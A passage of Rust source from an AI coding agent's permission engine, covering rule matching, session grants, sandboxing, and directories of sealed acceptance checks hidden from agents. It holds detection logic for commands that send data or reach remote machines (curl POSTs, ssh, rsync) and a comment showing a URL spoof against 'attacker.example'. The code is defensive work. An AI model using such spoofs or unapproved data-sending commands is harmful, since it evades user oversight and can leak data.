                        || a.starts_with("--method=") && !a.eq_ignore_ascii_case("--method=GET")
                })
                || (matches!(program, "http" | "https" | "xh") && matches!(sub.to_ascii_uppercase().as_str(), "POST" | "PUT" | "PATCH" | "DELETE"));
            (remote && sends).then(|| SENDS.to_string())
        }
        "ssh" | "scp" | "sftp" | "rsync" => {
            let remote = args.iter().any(|a| !a.starts_with('-') && (a.contains('@') || (a.contains(':') && !a.starts_with('/') && !a.starts_with('.'))));
            (remote || program == "ssh" && !positional.is_empty()).then(|| "acts on another machine".to_string())
        }
        _ => None,
    }
}

/// `prefix` begins with the words of `text` (`git push` and `git`).
fn starts_with_words(prefix: &str, text: &str) -> bool {
    let have: Vec<&str> = text.split_whitespace().collect();
    let want: Vec<&str> = prefix.split_whitespace().collect();
    !have.is_empty() && have.len() < want.len() && have.iter().zip(&want).all(|(a, b)| a.rsplit('/').next() == Some(*b) || a == b)
}

/// The words of `want` occur in `words` in order, the first one as a
/// program name (its basename).
fn words_in_order(words: &[String], want: &[&str]) -> bool {
    words.iter().enumerate().any(|(start, first)| {
        if first.rsplit('/').next() != Some(want[0]) {
            return false;
        }
        let mut need = want[1..].iter();
        let mut next = need.next();
        for word in &words[start + 1..] {
            match next {
                Some(w) if word == w => next = need.next(),
                Some(_) => {}
                None => break,
            }
        }
        next.is_none()
    })
}

fn is_local_host(host: &str) -> bool {
    // Parsed as the fetcher parses it (V14): `localhost?@attacker.example`
    // is localhost, `attacker.example#@localhost` is not.
    let name = crate::security::egress::host_of(&format!("http://{host}")).unwrap_or_default();
    let name = name.trim_start_matches('[').trim_end_matches(']');
    matches!(name, "localhost" | "127.0.0.1" | "::1" | "0.0.0.0") || name.ends_with(".localhost") || name.ends_with(".local")
}

/// What a call acts on, shortened to one line for a dialog or list (see
/// [`permission_target_full`] for the whole of it).
pub fn permission_target(tool: &str, input: &Value) -> String {
    if tool.starts_with("mcp__") {
        return String::new();
    }
    let detail = permission_target_full(tool, input).replace('\n', " ");
    if detail.chars().count() > 100 {
        format!("{}…", detail.chars().take(100).collect::<String>())
    } else {
        detail
    }
}

/// What a call acts on, in full (V10: a held command is shown whole before
/// it is approved), with control characters visible.
pub fn permission_target_full(tool: &str, input: &Value) -> String {
    crate::theme::reveal_controls(&target_as_written(tool, input))
}

fn target_as_written(tool: &str, input: &Value) -> String {
    match tool {
        "Bash" => input.get("command").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "Read" | "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => input
            .get("file_path")
            .or_else(|| input.get("notebook_path"))
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "Glob" | "Grep" => input
            .get("pattern")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string(),
        "WebFetch" => input.get("url").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "WebSearch" => input.get("query").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "Browser" => crate::tools::browser::call_label(input),
        "Computer" => crate::tools::computer::call_label(input),
        "Agent" => format!(
            "{}: {}",
            input.get("subagent_type").and_then(|v| v.as_str()).unwrap_or("general-purpose"),
            input.get("description").and_then(|v| v.as_str()).unwrap_or("")
        ),
        "Skill" => input.get("skill").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        "Talk" => crate::talk::tool::target(input),
        crate::tools::tell::TOOL => crate::tools::tell::target(input),
        name if name.starts_with("mcp__") => serde_json::to_string(input).unwrap_or_default(),
        _ => String::new(),
    }
}

/// Which list a configured rule belongs to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum RuleKind {
    Allow,
    Deny,
    Ask,
}

impl RuleKind {
    pub fn label(self) -> &'static str {
        match self {
            RuleKind::Allow => "Allow",
            RuleKind::Deny => "Deny",
            RuleKind::Ask => "Ask",
        }
    }
}

pub struct PermissionEngine {
    pub mode: RwLock<PermissionMode>,
    /// The user chose this mode themselves (command line, their settings, a
    /// key or a picker): see [`PermissionEngine::users_bypass`].
    mode_is_users: AtomicBool,
    /// The person switched on full autonomy (see `free`): one switch, shared
    /// with subagents' engines.
    free: Arc<AtomicBool>,
    allow: RwLock<Vec<Rule>>,
    deny: RwLock<Vec<Rule>>,
    ask: RwLock<Vec<Rule>>,
    pub cwd: PathBuf,
    pub(crate) additional_dirs: Vec<PathBuf>,
    /// "Don't ask again" grants in the order they were given, shared with
    /// subagents' engines.
    session_allowed: Arc<Mutex<Vec<SessionGrant>>>,
    pub interactive: bool,
    /// A scratch directory set for this engine; otherwise the session's
    /// (see [`init_scratch_dir`]). Files written there (probe scripts, test
    /// renders) never need approval.
    scratch: Option<PathBuf>,
    /// Directories holding sealed acceptance checks (see `harness`): no
    /// agent tool may read, list, search or change them, in any mode.
    sealed: Arc<RwLock<Vec<PathBuf>>>,
    /// The OS sandbox commands run in (see `tools::sandbox`), shared with
    /// subagents' engines.
    sandbox: Arc<RwLock<Option<crate::tools::sandbox::Policy>>>,
    /// The sandbox of [`PermissionMode::Sandbox`] where settings name none,
    /// made when it is first needed.
    mode_sandbox: std::sync::OnceLock<Option<crate::tools::sandbox::Policy>>,
    /// Whether the session began with a sandbox (see `offers_sandbox`).
    began_sandboxed: std::sync::OnceLock<bool>,
    /// A test the person agreed to, shared with subagents' engines.
    test: Arc<Mutex<Test>>,
    /// Files from the network that have not run yet, shared with subagents'
    /// engines.
    fetched: Arc<Mutex<fetched::Files>>,
    /// The mode the user had chosen when an agent began to plan.
    before_plan: Mutex<Option<PermissionMode>>,
}

/// While a system is tested that the person named: the sandbox in which
/// commands run without a question, and those that do.
#[derive(Default)]
struct Test {
    sandbox: Option<crate::tools::sandbox::Policy>,
    /// Kept when the test is over: what was let through because of the
    /// sandbox never runs outside it.
    commands: std::collections::HashMap<String, crate::tools::sandbox::Policy>,
}

static SCRATCH_DIR: std::sync::OnceLock<PathBuf> = std::sync::OnceLock::new();

/// Create the scratch directory of session `session_id` (private to the
/// user, under the system temp dir; a resumed session gets the same one
/// back) and return it. Later calls return the first directory.
pub fn init_scratch_dir(session_id: &str) -> Option<&'static Path> {
    if let Some(dir) = SCRATCH_DIR.get() {
        return Some(dir);
    }
    let user = std::env::var(if cfg!(windows) { "USERNAME" } else { "USER" }).unwrap_or_default();
    let parent = meccha_sys::path::temp_dirs()[0].join(format!("meccha-{}", if user.is_empty() { "user".into() } else { user }));
    let name: String = session_id.chars().filter(|c| c.is_ascii_alphanumeric() || *c == '-').collect();
    if name.is_empty() {
        return None;
    }
    // In a directory everyone can write to: never one another user made
    // first or swapped for a symlink (V12).
    let dir = crate::security::paths::private_dir(&parent, &name)?;
    Some(SCRATCH_DIR.get_or_init(|| dir))
}

#[cfg(test)]
thread_local! {
    /// One test's own: the real one is set once for the whole process and
    /// would stand in the prompt of every other test.
    pub static TEST_SCRATCH: std::cell::Cell<Option<&'static Path>> = const { std::cell::Cell::new(None) };
}

/// The scratch directory, once [`init_scratch_dir`] made it.
pub fn scratch_dir() -> Option<&'static Path> {
    #[cfg(test)]
    if let Some(own) = TEST_SCRATCH.get() {
        return Some(own);
    }
    SCRATCH_DIR.get().map(PathBuf::as_path)
}

/// `text` with the path of the scratch directory in words: nobody can judge
/// a folder by a name made of random letters.
pub fn name_scratch(text: &str) -> String {
    match scratch_dir() {
        Some(dir) => named_in(text, dir),
        None => text.to_string(),
    }
}

fn named_in(text: &str, dir: &Path) -> String {
    text.replace(&dir.display().to_string(), "<Meccha's scratch folder>")
}

impl PermissionEngine {
    pub fn new(
        cwd: PathBuf,
        mut additional_dirs: Vec<PathBuf>,
        mode: PermissionMode,
        interactive: bool,
        settings: &PermissionsSettings,
        allowed_cli: &[String],
        disallowed_cli: &[String],
    ) -> Self {
        let mut allow: Vec<Rule> = settings.allow.iter().map(|s| Rule::parse(s)).collect();
        allow.extend(allowed_cli.iter().map(|s| Rule::parse(s)));
        let mut deny: Vec<Rule> = settings.deny.iter().map(|s| Rule::parse(s)).collect();
        deny.extend(disallowed_cli.iter().map(|s| Rule::parse(s)));
        let ask: Vec<Rule> = settings.ask.iter().map(|s| Rule::parse(s)).collect();
        for raw in &settings.additional_directories {
            let p = resolve_user_path(raw, &cwd);
            if !additional_dirs.contains(&p) {
                additional_dirs.push(p);
            }
        }
        // Notes on this folder are written like files in it.
        additional_dirs.extend(crate::memory::own::written(&cwd));
        Self {
            mode: RwLock::new(mode),
            mode_is_users: AtomicBool::new(false),
            free: Default::default(),
            allow: RwLock::new(allow),
            deny: RwLock::new(deny),
            ask: RwLock::new(ask),
            cwd,
            additional_dirs,
            session_allowed: Arc::new(Mutex::new(Vec::new())),
            interactive,
            scratch: None,
            sealed: Arc::new(RwLock::new(Vec::new())),
            sandbox: Arc::new(RwLock::new(None)),
            fetched: Default::default(),
            mode_sandbox: Default::default(),
            began_sandboxed: Default::default(),
            test: Default::default(),
            before_plan: Mutex::new(None),
        }
    }

    /// Run commands in `policy` from now on (None: unsandboxed).
    pub fn set_sandbox(&self, policy: Option<crate::tools::sandbox::Policy>) {
        *self.sandbox.write().unwrap() = policy;
    }

    /// The sandbox commands run in, if any: the one from settings, and in
    /// sandbox mode always one, without an open network.
    pub fn sandbox(&self) -> Option<crate::tools::sandbox::Policy> {
        let configured = self.sandbox.read().unwrap().clone();
        if self.current_mode() != PermissionMode::Sandbox {
            return configured;
        }
        configured.map(crate::tools::sandbox::Policy::enforced).or_else(|| {
            self.mode_sandbox.get_or_init(|| crate::tools::sandbox::for_mode(&self.cwd, &self.additional_dirs)).clone()
        })
    }

    /// Can this system hold commands to the workspace?
    pub fn sandbox_available(&self) -> bool {
        self.sandbox.read().unwrap().is_some()
            || self.mode_sandbox.get_or_init(|| crate::tools::sandbox::for_mode(&self.cwd, &self.additional_dirs)).is_some()
    }

    /// Whether Bash is described to the model with its sandbox parameter.
    /// Settled once: a description that changed with the mode would have the
    /// server read the whole prompt again, and a refused command's result
    /// says the same when it matters.
    pub fn offers_sandbox(&self) -> bool {
        *self.began_sandboxed.get_or_init(|| self.sandbox().is_some())
    }

    /// Commands run without a question in `sandbox` from now on, `None`: no
    /// longer.
    pub fn set_test(&self, sandbox: Option<crate::tools::sandbox::Policy>) {
        self.test.lock().unwrap().sandbox = sandbox;
    }

    pub fn tests_unasked(&self) -> bool {
        self.test.lock().unwrap().sandbox.is_some()
    }

    /// In these modes a person is asked about every command that could do
    /// something.
    pub fn asks_about_commands(&self) -> bool {
        matches!(self.current_mode(), PermissionMode::Default | PermissionMode::AcceptEdits)
    }

    /// Whether a command somebody would be asked about runs without that,
    /// in the sandbox of the agreed test. A rule of the person's own that
    /// asks still does, and so do files that later run by themselves.
    pub fn runs_as_test(&self, input: &Value) -> bool {
        let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
        // Without a test nothing is started to find out.
        let free = self.tests_unasked()
            && self.asks_about_commands()
            && crate::tools::sandbox::wants_sandbox(input)
            && crate::scope::fence::holds(command)
            && crate::shell::with_cwd(&self.cwd, || {
                self.matching_rule(RuleKind::Ask, "Bash", input).is_none()
                    && [RuleKind::Deny, RuleKind::Ask].iter().all(|kind| self.rule_reached(*kind, command).is_none())
                    && self.writes_protected(command).is_none()
            });
        let mut test = self.test.lock().unwrap();
        // The mode may have changed since.
        let fits = |s: &crate::tools::sandbox::Policy| s.level == crate::tools::sandbox::Level::ReadOnly || self.current_mode().edits_freely();
        match test.sandbox.clone().filter(|s| free && fits(s)) {
            Some(sandbox) => {
                test.commands.insert(command.to_string(), sandbox);
                true
            }
            None => {
                test.commands.remove(command);
                false
            }
        }
    }

    /// The sandbox `command` was let through for (see `runs_as_test`).
    pub fn test_sandbox(&self, command: &str) -> Option<crate::tools::sandbox::Policy> {
        self.test.lock().unwrap().commands.get(command).filter(|_| self.current_mode() != PermissionMode::BypassPermissions).cloned()
    }

    /// An agent begins to plan. The mode the user had chosen is remembered.
    pub fn enter_plan(&self) {
        let mode = self.chosen_mode();
        if mode != PermissionMode::Plan {
            let users = self.mode_is_users.load(Ordering::SeqCst);
            *self.before_plan.lock().unwrap() = users.then_some(mode);
            self.set_mode(PermissionMode::Plan);
        }
    }

    /// The wider mode the user had chosen before the plan, if any.
    fn after_plan(&self) -> Option<PermissionMode> {
        (*self.before_plan.lock().unwrap()).filter(|mode| matches!(mode, PermissionMode::Sandbox | PermissionMode::BypassPermissions))
    }

    /// The user approved the plan and wants no question about each edit:
    /// back to the wider mode they had chosen themselves, else to accepting
    /// edits.
    pub fn leave_plan(&self) -> PermissionMode {
        match self.after_plan() {
            Some(mode) => self.put_users_mode(mode),
            None => self.set_mode(PermissionMode::AcceptEdits),
        }
        self.current_mode()
    }

    /// Let writes into `dir` through without asking (see [`init_scratch_dir`]).
    pub fn with_scratch(mut self, dir: Option<&Path>) -> Self {
        self.scratch = dir.map(crate::config::normalize_path);
        self
    }

    fn scratch(&self) -> Option<&Path> {
        match &self.scratch {
            Some(dir) => Some(dir),
            None => scratch_dir(),
        }
    }

    fn in_scratch(&self, path: &Path) -> bool {
        in_dir(path, self.scratch())
    }

    /// The engine of a helper. `mode`: from the chosen one, for full autonomy
    /// is shared and ends for all at once.
    pub fn child(&self, mode: PermissionMode) -> Self {
        let effective = if *self.mode.read().unwrap() == PermissionMode::Plan {
            PermissionMode::Plan
        } else {
            mode
        };
        Self {
            mode: RwLock::new(effective),
            mode_is_users: AtomicBool::new(self.chose_bypass()),
            free: self.free.clone(),
            allow: RwLock::new(self.allow.read().unwrap().clone()),
            deny: RwLock::new(self.deny.read().unwrap().clone()),
            ask: RwLock::new(self.ask.read().unwrap().clone()),
            cwd: self.cwd.clone(),
            additional_dirs: self.additional_dirs.clone(),
            session_allowed: self.session_allowed.clone(),
            interactive: false,
            scratch: self.scratch.clone(),
            sealed: self.sealed.clone(),
            sandbox: self.sandbox.clone(),
            test: self.test.clone(),
            fetched: self.fetched.clone(),
            mode_sandbox: Default::default(),
            began_sandboxed: Default::default(),
            before_plan: Mutex::new(None),
        }
    }

    /// Hide `dir` (a session's sealed checks) from every agent tool. Shared
    /// with subagents' engines.
    pub fn seal_dir(&self, dir: &Path) {
        let dir = crate::config::normalize_path(dir);
        let mut sealed = self.sealed.write().unwrap();
        if !sealed.contains(&dir) {
            sealed.push(dir);
        }
    }

    /// Why a call would touch a sealed directory: a file tool whose path is
    /// in one (or, while it holds checks, contains one, as a recursive
    /// search from an ancestor would), or a shell command that names one.
    fn sealed_reason(&self, tool: &str, input: &Value) -> Option<String> {
        let sealed = self.sealed.read().unwrap();
        if sealed.is_empty() {
            return None;
        }
        let reason = || {
            "the sealed acceptance checks are hidden from agents (Meccha runs them itself at the audit). Do not try to read, search, list or change them; work toward the goal itself".to_string()
        };
        let active = |dir: &Path| dir.join("checks.json").exists();
        if tool == "Bash" || tool == "BashOutput" {
            let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
            let home = dirs::home_dir();
            for dir in sealed.iter() {
                let text = dir.to_string_lossy().to_string();
                let mut forms = vec![text.clone()];
                if let Some(home) = &home {
                    if let Ok(rest) = dir.strip_prefix(home) {
                        forms.push(format!("~/{}", rest.display()));
                        forms.push(format!("$HOME/{}", rest.display()));
                        forms.push(format!("${{HOME}}/{}", rest.display()));
                    }
                }
                if forms.iter().any(|f| command.contains(f.as_str())) {
                    return Some(reason());
                }
                // Any spelling of the directory's own name, while it holds checks.
                if active(dir) {
                    if let Some(name) = dir.file_name().and_then(|n| n.to_str()) {
                        if command.contains(name) {
                            return Some(reason());
                        }
                    }
                }
            }
            // However it gets there: `cd` in steps, a pattern, a link.
            let real: Vec<PathBuf> = sealed.iter().filter(|dir| active(dir)).map(|dir| crate::security::paths::resolve_real(dir)).collect();
            if !real.is_empty() {
                let steps = crate::shell::reach::reach(command, &self.cwd).steps;
                let touched = steps.iter().flat_map(|s| s.touches()).flat_map(|(_, place)| place.paths);
                if touched.into_iter().any(|p| real.iter().any(|dir| p.starts_with(dir)))
                    || steps.iter().flat_map(|s| s.searches()).flat_map(|place| place.paths).any(|p| real.iter().any(|dir| dir.starts_with(&p) || p.starts_with(dir)))
                {
                    return Some(reason());
                }
            }
            return None;
        }
        let paths: Vec<&str> = ["file_path", "path", "notebook_path", "pattern"]
            .iter()
            .filter_map(|k| input.get(*k).and_then(|v| v.as_str()))
            .collect();
        for raw in paths {
            let raw = raw.trim();
            if raw.is_empty() {
                continue;
            }
            for dir in sealed.iter() {
                if let Some(name) = dir.file_name().and_then(|n| n.to_str()) {
                    if raw.contains(name) && active(dir) {
                        return Some(reason());
                    }
                }
            }
            let path = crate::config::normalize_path(&resolve_user_path(raw, &self.cwd));
            for dir in sealed.iter() {
                if path.starts_with(dir) || (dir.starts_with(&path) && path != Path::new("") && active(dir)) {
                    return Some(reason());
                }
            }
        }
        // And wherever else in the call a file is named.
        let named = files_of(tool, input, &self.cwd);
        let within = |path: &Path, dir: &Path| path.starts_with(dir) || path.starts_with(crate::security::paths::resolve_real(dir));
        if named.iter().any(|(path, _)| sealed.iter().any(|dir| within(path, dir) || active(dir) && within(dir, path))) {
            return Some(reason());
        }
        None
    }

    /// The mode calls are judged by. Full autonomy is the bypass the person
    /// chose for as long as it is on; the mode they chose before stays
    /// (see [`Self::chosen_mode`]) and counts again when it ends.
    pub fn current_mode(&self) -> PermissionMode {
        if self.full_autonomy() { PermissionMode::BypassPermissions } else { self.chosen_mode() }
    }

    /// The mode that was chosen, whether or not full autonomy is on.
    pub fn chosen_mode(&self) -> PermissionMode {
        *self.mode.read().unwrap()
    }

    /// Change the mode for a reason other than the user choosing it (a tool,
    /// an approved plan, an agent definition).
    pub fn set_mode(&self, mode: PermissionMode) {
        self.mode_is_users.store(false, Ordering::SeqCst);
        *self.mode.write().unwrap() = mode;
    }

    /// The user chose `mode`: on the command line, in their own settings, or
    /// in the app. One that asks ends full autonomy; planning and refusing
    /// only hold it back.
    pub fn set_users_mode(&self, mode: PermissionMode) {
        if matches!(mode, PermissionMode::Default | PermissionMode::AcceptEdits | PermissionMode::Sandbox) {
            self.put_full_autonomy(false, "they chose a mode that asks");
        }
        self.put_users_mode(mode);
    }

    fn put_users_mode(&self, mode: PermissionMode) {
        // In a session an agent's shell started, that agent is who chooses.
        let mode = crate::security::daemon_guard::at_most(mode);
        let bypassed = self.chosen_mode() == PermissionMode::BypassPermissions;
        if self.interactive && bypassed != (mode == PermissionMode::BypassPermissions) {
            crate::security::audit::record(if bypassed { "bypass-off" } else { "bypass-on" }, "permission mode", &self.cwd.display().to_string(), "chosen by the user");
        }
        *self.before_plan.lock().unwrap() = None;
        *self.mode.write().unwrap() = mode;
        self.mode_is_users.store(true, Ordering::SeqCst);
    }

    /// The mode this process was started in (its command line, or the user's
    /// settings): the user's choice, unless an agent's shell started it.
    pub fn start_in(&self, mode: PermissionMode) {
        let bypass = mode == PermissionMode::BypassPermissions;
        let by_agent = bypass && crate::security::daemon_guard::own_agent_session().is_some();
        if bypass {
            let by = if by_agent { "a session an agent started" } else { "the session began in it" };
            crate::security::audit::record("bypass-on", "permission mode", &self.cwd.display().to_string(), by);
        }
        if by_agent {
            self.set_mode(mode);
        } else {
            self.set_users_mode(mode);
        }
    }

    /// Bypass that the user chose, by the mode or by full autonomy: nothing
    /// asks and nothing is held, in a mission too, whether or not anyone is
    /// there. Bypass from any other source still leaves pushes, deploys and
    /// messages to the user while a mission runs.
    pub fn users_bypass(&self) -> bool {
        self.full_autonomy() || self.chose_bypass()
    }

    fn chose_bypass(&self) -> bool {
        self.chosen_mode() == PermissionMode::BypassPermissions && self.mode_is_users.load(Ordering::SeqCst)
    }

    pub fn within_workspace(&self, path: &Path) -> bool {
        let resolved = crate::config::normalize_path(path);
        if resolved.starts_with(&self.cwd) {
            return true;
        }
        self.additional_dirs.iter().any(|dir| resolved.starts_with(dir))
    }

    fn rules(&self, kind: RuleKind) -> &RwLock<Vec<Rule>> {
        match kind {
            RuleKind::Allow => &self.allow,
            RuleKind::Deny => &self.deny,
            RuleKind::Ask => &self.ask,
        }
    }

    /// The configured rules (settings files and `--allowedTools` /
    /// `--disallowedTools`), deny first.
    pub fn configured_rules(&self) -> Vec<(RuleKind, String)> {
        let mut out = Vec::new();
        for kind in [RuleKind::Deny, RuleKind::Ask, RuleKind::Allow] {
            out.extend(self.rules(kind).read().unwrap().iter().map(|r| (kind, r.raw.trim().to_string())));
        }
        out
    }

    /// Drop a configured rule for the rest of this session.
    /// Add a rule for the rest of the session (and what is configured).
    pub fn add_rule(&self, kind: RuleKind, raw: &str) -> bool {
        let mut rules = self.rules(kind).write().unwrap();
        if rules.iter().any(|r| r.raw.trim() == raw.trim()) {
            return false;
        }
        rules.push(Rule::parse(raw));
        true
    }

    pub fn remove_rule(&self, kind: RuleKind, raw: &str) -> bool {
        let mut rules = self.rules(kind).write().unwrap();
        let before = rules.len();
        rules.retain(|r| r.raw.trim() != raw.trim());
        rules.len() != before
    }

    /// "Don't ask again" answers given this session, oldest first.
    pub fn session_grants(&self) -> Vec<SessionGrant> {
        self.session_allowed.lock().unwrap().clone()
    }

    pub fn revoke_grant(&self, grant: &SessionGrant) -> bool {
        let mut grants = self.session_allowed.lock().unwrap();
        let before = grants.len();
        grants.retain(|g| g != grant);
        grants.len() != before
    }

    /// Remember an "allow, don't ask again" answer for the rest of the session.
    /// The scope is exactly what [`session_grant`] describes to the user.
    pub fn remember_session(&self, tool: &str, input: &Value) {
        if let Some((tool, input)) = crate::tools::registry::permission_alias(tool, input) {
            return self.remember_session(&tool, &input);
        }
        let grant = session_grant_with(tool, input, &self.cwd, self.scratch());
        if !acts::may_last(tool, input) && !matches!(grant, SessionGrant::Domain(_)) {
            return;
        }
        let each = match grant {
            SessionGrant::Sending { tool, to } => to.into_iter().map(|one| SessionGrant::Sending { tool: tool.clone(), to: vec![one] }).collect(),
            SessionGrant::BashPrefixes(prefixes) => prefixes.into_iter().map(SessionGrant::BashPrefix).collect(),
            SessionGrant::Sites(sites) => sites.into_iter().map(|s| SessionGrant::Sites(vec![s])).collect(),
            SessionGrant::Programs(programs) => programs.into_iter().map(|p| SessionGrant::Programs(vec![p])).collect(),
            // The answer was about a host; the call it came up in was seen
            // too, and is covered as it stands.
            grant @ SessionGrant::Domain(_) if tool != "WebFetch" => vec![grant, as_shown(tool, input, &self.cwd)],
            grant => vec![grant],
        };
        let mut grants = self.session_allowed.lock().unwrap();
        for grant in each {
            if !grants.contains(&grant) {
                grants.push(grant);
            }
        }
    }

    fn session_allows(&self, tool: &str, input: &Value) -> bool {
        if !acts::of_call(tool, input).is_empty() {
            return self.may_act(tool, input, true);
        }
        // Others are heard in a call: no earlier yes counts for them.
        if tool == "Computer" && crate::tools::listen::asks_each_time(input) {
            return false;
        }
        let grants = self.session_allowed.lock().unwrap();
        if grants.is_empty() {
            return false;
        }
        // A yes to exactly this call.
        if grants.contains(&as_shown(tool, input, &self.cwd)) {
            return true;
        }
        match session_grant_with(tool, input, &self.cwd, self.scratch()) {
            // Letting a host be reached is no answer to what the call does.
            SessionGrant::Domain(_) if tool != "WebFetch" => match usual_grant(tool, input, &self.cwd, self.scratch()) {
                SessionGrant::Sites(sites) => sites.into_iter().all(|s| grants.contains(&SessionGrant::Sites(vec![s]))),
                grant => grants.contains(&grant),
            },
            SessionGrant::Sites(sites) => sites.into_iter().all(|s| grants.contains(&SessionGrant::Sites(vec![s]))),
            SessionGrant::Programs(programs) => programs.into_iter().all(|p| grants.contains(&SessionGrant::Programs(vec![p]))),
            grant => grants.contains(&grant),
        }
    }

    /// Whether the person lets everything happen that this call sends,
    /// deletes or shares: by their own rules, and for sending also by a yes
    /// for this place and to these (`earlier`). What comes with it is work
    /// there and needs its own.
    fn may_act(&self, tool: &str, input: &Value, earlier: bool) -> bool {
        let given = |effect: &String| match effect.as_str() {
            acts::POSTS => acts::sending::of_call(tool, input).iter().all(|s| {
                let to_these = |g: &SessionGrant| matches!(g, SessionGrant::Sending { tool: t, to } if t == tool && to.iter().any(|(place, whom)| *place == s.place && acts::whom::covers(whom, &s.whom())));
                !s.place.is_empty() && (self.rule_gives(tool, effect, &s.place) || earlier && self.session_allowed.lock().unwrap().iter().any(to_these))
            }),
            _ => places_of(tool, input, effect).iter().all(|place| self.rule_gives(tool, effect, place)),
        };
        let effects = acts::of_call(tool, input);
        !effects.is_empty() && effects.iter().all(given) && (acts::sending::alone(tool, input) || self.may_work(tool, input))
    }

    fn rule_gives(&self, tool: &str, effect: &str, place: &str) -> bool {
        self.allow.read().unwrap().iter().any(|r| r.gives_there(tool, effect, place))
    }

    /// What a command or a server's tool sends, where its place and who gets
    /// it are certain and it does nothing else; see [`sent`].
    pub fn told_sends(&self, tool: &str, input: &Value) -> Option<Vec<acts::Sending>> {
        if let Some((tool, input)) = crate::shell::with_cwd(&self.cwd, || crate::tools::registry::permission_alias(tool, input)) {
            return self.told_sends(&tool, &input);
        }
        let ours = |path: &Path| (self.within_workspace(path) || self.in_scratch(path)) && self.file_rule(RuleKind::Deny, path, false).or_else(|| self.file_rule(RuleKind::Ask, path, false)).is_none();
        crate::shell::with_cwd(&self.cwd, || sent::of(tool, input, &self.cwd, &ours))
    }

    /// Whether rules of the person's own let this happen while nobody is
    /// there.
    pub fn given_beforehand(&self, tool: &str, input: &Value) -> bool {
        self.may_act(tool, input, false)
    }

    /// The rules that are missing for that; none where no rule can: for
    /// paying, and where it is not known what it would be a rule for.
    fn rules_missing(&self, tool: &str, input: &Value) -> Option<Vec<String>> {
        let mut out: Vec<String> = Vec::new();
        for effect in acts::of_call(tool, input) {
            let (word, _) = GIVEN.iter().find(|(_, e)| *e == effect)?;
            for place in places_of(tool, input, &effect).into_iter().filter(|p| !self.rule_gives(tool, &effect, p)) {
                let rule = format!("{tool}({word}:{place})");
                if !Rule::parse(&rule).gives_there(tool, &effect, &place) {
                    return None;
                }
                if !out.contains(&rule) {
                    out.push(rule);
                }
            }
        }
        if !acts::sending::alone(tool, input) && !self.may_work(tool, input) {
            let places = if tool == "Browser" { crate::tools::browser::sites(input) } else { crate::tools::computer::programs(input) };
            for place in places {
                // Their own mouse is asked for by itself.
                if place.is_empty() || place == meccha_desk::hands::MOUSE {
                    return None;
                }
                out.push(if tool == "Browser" { format!("Browser(domain:{place})") } else { format!("Computer({place})") });
            }
        }
        (!out.is_empty()).then_some(out)
    }

    /// Why a call that sends, deletes, pays or gives access waits for the
    /// person, and what they could have allowed beforehand: for the agent,
    /// and for the end of a run in which nobody could be asked.
    pub fn waits_for_the_person(&self, tool: &str, input: &Value) -> Option<String> {
        let effects = acts::of_call(tool, input);
        if effects.is_empty() {
            return None;
        }
        let mut places: Vec<String> = Vec::new();
        effects.iter().flat_map(|e| places_of(tool, input, e)).filter(|p| !p.is_empty()).for_each(|p| if !places.contains(&p) { places.push(p) });
        let at = if places.is_empty() { String::new() } else { format!(" {} {}", if tool == "Browser" { "on" } else { "in" }, places.join(" and ")) };
        let what = format!("it {}{at}", effects.join(" and "));
        Some(match self.rule_to_allow(tool, input) {
            Some(rules) => format!("{what}; only the person allows that, now or beforehand with `{rules}` in their own settings or after --allowed-tools"),
            None => format!("{what}; the person is asked about that each time"),
        })
    }

    /// Whether every site or program of this call is one Meccha may work in.
    fn may_work(&self, tool: &str, input: &Value) -> bool {
        let places = if tool == "Browser" { crate::tools::browser::sites(input) } else { crate::tools::computer::programs(input) };
        let given = |place: &String| {
            let one = if tool == "Browser" { serde_json::json!({"action": "click", "@page": {"sites": [place]}}) } else { serde_json::json!({"action": "click", "program": place}) };
            self.allow.read().unwrap().iter().any(|r| r.allows(tool, &one, &self.cwd)) || self.session_allows(tool, &one)
        };
        !places.is_empty() && places.iter().all(|p| !p.is_empty() && given(p))
    }

    /// Rules to allow that can never count, as warnings.
    pub fn unusable_rule_warnings<'a>(allow: impl IntoIterator<Item = &'a str>) -> Vec<String> {
        let vague = |raw: &&str| {
            let rule = Rule::parse(raw);
            rule.gives().is_some_and(|(effect, _)| effect != acts::POSTS) && !rule.names_one_place()
        };
        allow.into_iter().filter(vague).map(|raw| format!("ignored rule {}: deleting for good and giving access are allowed for one named program or site", raw.trim())).collect()
    }

    /// The call as the person is asked about it: noted on it whether working
    /// there is allowed already, so that a lasting yes is for sending.
    pub fn as_asked(&self, tool: &str, mut shown: Value) -> Value {
        if !acts::sending::of_call(tool, &shown).is_empty() && self.may_work(tool, &shown) {
            shown[if tool == "Browser" { "@page" } else { "@desk" }]["works"] = Value::Bool(true);
        }
        shown
    }

    /// A Bash command whose every segment is read-only, allowed by a rule,
    /// or covered by a session prefix grant.
    fn bash_segments_allowed(&self, command: &str) -> bool {
        let command = crate::shell::strip_cd_cwd(command, &self.cwd);
        let Some(segments) = crate::shell::parse(command).map(|s| crate::shell::bind_variables(&s)) else { return false };
        if segments.is_empty() {
            return false;
        }
        let allow = self.allow.read().unwrap();
        let grants = self.session_allowed.lock().unwrap();
        // Shell writes are edits: into the scratch directory always, and into
        // the workspace once edits there are allowed.
        let edits = self.current_mode().edits_freely() || grants.contains(&SessionGrant::WorkspaceEdits);
        let ruled = |path: &Path| self.file_rule(RuleKind::Deny, path, true).or_else(|| self.file_rule(RuleKind::Ask, path, true)).is_some();
        let writable = |path: &Path| (self.in_scratch(path) || (edits && self.within_workspace(path) && !ruled(path))) && self.shell_may_write(path);
        let places = segment_places(command, &self.cwd, segments.len());
        segments.iter().zip(&places).all(|(segment, (dirs, targets))| {
            let segment = &without_writes_where(segment, targets, &writable);
            if crate::shell::segment_read_only(segment) || makes_dirs_where(segment, dirs, &writable) {
                return true;
            }
            // Rules and prefixes cover the program, not file writes around
            // it, nor environment changes they do not name.
            if segment.writes_file() {
                return false;
            }
            if !segment.assignments.is_empty() {
                return grants.iter().any(|grant| grant.covers(segment, &self.cwd));
            }
